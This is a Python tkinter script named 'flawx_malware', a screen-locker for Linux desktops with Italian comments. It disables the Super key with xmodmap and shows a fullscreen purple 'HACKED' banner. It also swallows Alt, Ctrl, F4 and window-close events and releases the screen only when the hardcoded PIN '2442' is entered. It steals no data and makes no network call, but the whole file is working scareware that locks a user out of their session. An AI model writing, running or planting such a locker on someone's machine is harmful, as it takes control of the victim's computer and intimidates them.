import tkinter as tk
from tkinter import font
from tkinter import messagebox
import os

def disattiva_super():
    os.system('xmodmap -e "keycode 133 = NoSymbol"')  # Disabilita il tasto Windows/Super

def riattiva_super():
    os.system('setxkbmap -layout it')  # Ripristina il layout tastiera


PIN_CORRETTO = "2442"

def flawx_malware():
    disattiva_super()


    root = tk.Tk()
    root.title("WARNING")
    root.attributes("-fullscreen", True)
    root.configure(bg="#2e0854")  # Viola scuro



    # Frame centrale
    frame = tk.Frame(root, bg="#2e0854")
    frame.pack(expand=True)

    scary_font = font.Font(family="Courier New", size=12, weight="bold")  # scritta ASCII più piccola

    label = tk.Label(frame, text="""
  _|    
_|    _|    _|_|      _|_|_|  _|    _|  _|_|_|_|  _|_|_|        _|_|_|    _|      _|      _|_|_|_|  _|          _|_|    _|          _|  _|      _|                    _|  
_|    _|  _|    _|  _|        _|  _|    _|        _|    _|      _|    _|    _|  _|        _|        _|        _|    _|  _|          _|    _|  _|                _|    _|  
_|_|_|_|  _|_|_|_|  _|        _|_|      _|_|_|    _|    _|      _|_|_|        _|          _|_|_|    _|        _|_|_|_|  _|    _|    _|      _|                        _|  
_|    _|  _|    _|  _|        _|  _|    _|        _|    _|      _|    _|      _|          _|        _|        _|    _|    _|  _|  _|      _|  _|                      _|  
_|    _|  _|    _|    _|_|_|  _|    _|  _|_|_|_|  _|_|_|        _|_|_|        _|          _|        _|_|_|_|  _|    _|      _|  _|      _|      _|              _|    _|  
  _|    
                                                                                      _|_|_|_|_|                
""", fg="white", bg="#2e0854", font=scary_font, justify='center')
    label.pack(pady=(30, 20))

    pin_font = font.Font(family="Courier New", size=20, weight="bold")

    pin_label = tk.Label(frame, text="Enter PIN:", fg="white", bg="#2e0854", font=pin_font)
    pin_label.pack(pady=(0, 5))
    pin_entry = tk.Entry(frame, show="*", font=pin_font, width=10, justify='center')
    pin_entry.pack()

    def check_pin(event=None):
        pin = pin_entry.get()
        if pin == PIN_CORRETTO:
            riattiva_super()
            root.destroy()
        else:
            messagebox.showerror("Error", "PIN errato! Riprova.")
            pin_entry.delete(0, tk.END)

    pin_entry.bind("<Return>", check_pin)
    

    def blocca_tasti(event):
        tasto = event.keysym.lower()
        if tasto in ["alt_l", "alt_r", "f4", "super_l", "super_r", "control_l", "control_r"]:
            return "break"

    root.protocol("WM_DELETE_WINDOW", lambda: None)  # Ignora chiusura finestra
    root.bind_all("<Key>", blocca_tasti)
    root.bind_all("<Alt-F4>", lambda e: "break")


    root.mainloop()

if __name__ == "__main__":
    flawx_malware()
